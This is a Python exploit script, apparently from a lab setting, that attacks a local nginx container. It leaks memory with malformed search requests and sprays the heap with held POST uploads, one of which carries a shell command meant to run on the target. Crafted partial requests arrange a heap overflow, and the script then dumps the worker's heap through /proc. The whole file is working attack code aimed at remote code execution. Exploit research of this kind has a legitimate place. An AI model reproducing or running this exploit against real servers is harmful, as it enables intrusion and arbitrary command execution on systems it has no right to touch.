import socket, struct, time, os, sys, json, subprocess

PORT = int(os.environ.get("LAB_PORT", "19323"))
HOST = "127.0.0.1"
BODY_LEN = 4000
N_SPRAY = int(os.environ.get("N_SPRAY", "8"))
N_POSTV = int(os.environ.get("N_POSTV", "24"))
N_PAD = int(os.environ.get("N_PAD", "9"))
K_ESC = int(os.environ.get("K_ESC", "1005"))
CMD = os.environ.get("CMD", "id > /tmp/rce_proof")
MODE = os.environ.get("MODE", "complete")
OUT = os.environ.get("DUMP_OUT", "/root/phase10_tx/c7lab/heapdump_v2.bin")
META = OUT + ".json"
CLOSE_V = os.environ.get("CLOSE_V", "0") == "1"
HOLD = float(os.environ.get("HOLD", "3"))
A_PAD_HDR = int(os.environ.get("A_PAD_HDR", "0"))

def conn(): return socket.create_connection((HOST, PORT), timeout=5)

def send_raw(req, t=6):
    s = socket.socket(); s.settimeout(t); s.connect((HOST, PORT)); s.sendall(req); ch = []
    try:
        while True:
            d = s.recv(8192)
            if not d: break
            ch.append(d)
    except socket.timeout: pass
    s.close(); return b"".join(ch)

def warmup_leak(warm=40):
    for _ in range(warm):
        send_raw(b"GET /search/" + b"+" * 300 + b" HTTP/1.1\r\nHost:x\r\nConnection:close\r\n\r\n")
    return send_raw(b"GET /search/" + b"+" * 350 + b" HTTP/1.1\r\nHost:x\r\nConnection:close\r\n\r\n")

def up(s, body):
    s.sendall(b"POST /api/upload HTTP/1.1\r\nHost: l\r\nContent-Length: " + str(BODY_LEN + 1).encode() +
              b"\r\nConnection: keep-alive\r\n\r\n")
    time.sleep(0.002); s.sendall(body)

def make_cmd(cmd):
    p = cmd.encode() + b"\x00"
    return p + b"A" * (BODY_LEN - len(p))

def make_tiled(a, b):
    return (struct.pack("<QQQ", a, b, 0) * (BODY_LEN // 24 + 1))[:BODY_LEN]

def find_worker():
    out = subprocess.check_output(["docker", "top", "c7nginx", "-eo", "pid,cmd"]).decode()
    for line in out.splitlines():
        if "nginx: worker process" in line:
            return int(line.split()[0])
    return None

def dump_heap():
    pid = find_worker()
    print("worker host pid:", pid)
    maps = open("/proc/%d/maps" % pid).read().splitlines()
    regs = []
    heap_lo, heap_hi = None, None
    for l in maps:
        p = l.split(); lo, hi = [int(x, 16) for x in p[0].split("-")]
        regs.append([lo, hi, p[1], p[5] if len(p) > 5 else ""])
        if len(p) > 5 and p[5] == "[heap]":
            heap_lo = lo if heap_lo is None else min(heap_lo, lo)
            heap_hi = hi if heap_hi is None else max(heap_hi, hi)
    print("heap range: %x-%x (size %#x)" % (heap_lo, heap_hi, heap_hi - heap_lo))
    with open("/proc/%d/mem" % pid, "rb", 0) as f:
        f.seek(heap_lo); data = f.read(heap_hi - heap_lo)
    with open(OUT, "wb") as f: f.write(data)
    with open(META, "w") as f:
        json.dump({"pid": pid, "heap_lo": heap_lo, "heap_hi": heap_hi, "maps": regs}, f)
    print("dumped", len(data), "bytes to", OUT)

def main():
    t0 = time.time()
    warmup_leak(40)
    print("[%.2f] warmup+leak done" % (time.time()-t0)); sys.stdout.flush()
    sprays = []
    for i in range(N_SPRAY):
        s = conn(); up(s, make_cmd(CMD) if i == 0 else make_tiled(0x1111111122222222, 0x3333333344444444)); sprays.append(s)
        time.sleep(0.012)
    time.sleep(0.4)
    # a: rift request, partial headers (parked before dispatch)
    payload = b"A" * N_PAD + b"+" * K_ESC + bytes.fromhex(os.environ.get("TARGET_HEX", "5959"))
    a = conn()
    hdr = b"GET /api/v1/" + payload + b" HTTP/1.1\r\nHost:l\r\n"
    if A_PAD_HDR:
        hdr += b"X-Pad: " + b"B" * A_PAD_HDR + b"\r\n"
    a.sendall(hdr)
    time.sleep(0.2)
    # postv tiled sprays
    postv = []
    for _ in range(N_POSTV):
        try:
            s = conn(); up(s, make_tiled(0x1111111122222222, 0x3333333344444444)); postv.append(s)
        except Exception as e: print("postv fail", e)
        time.sleep(0.005)
    time.sleep(0.3)
    # Z: tiny partial GET (request pool allocated, no dispatch, no cleanup)
    z = conn()
    z.sendall(b"GET /api/v1/ HTTP/1.1\r\nHost:l\r\n")
    time.sleep(0.1)
    # v: victim held POST tiled
    v = conn(); up(v, make_tiled(0x1111111122222222, 0x3333333344444444))
    time.sleep(0.25)
    print("[%.2f] Z+v parked" % (time.time()-t0)); sys.stdout.flush()
    # close Z -> free its request pool (hole before v's pool)
    z.close()
    time.sleep(0.2)
    # complete a headers -> rewrite -> S alloc -> overflow
    a.sendall(b"X-Delay:60\r\nConnection:close\r\n\r\n")
    print("[%.2f] a completed" % (time.time()-t0)); sys.stdout.flush()
    time.sleep(0.9)
    if MODE == "complete":
        dump_heap()
    if CLOSE_V:
        v.close()
        print("[%.2f] v closed" % (time.time()-t0)); sys.stdout.flush()
        time.sleep(0.6)
    time.sleep(HOLD)
    for s in sprays + postv + [a, v]:
        try: s.close()
        except Exception: pass

if __name__ == "__main__":
    main()
